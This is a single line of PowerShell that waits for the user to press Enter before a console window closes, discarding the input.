Read-Host 'Press Enter to close' | Out-Null
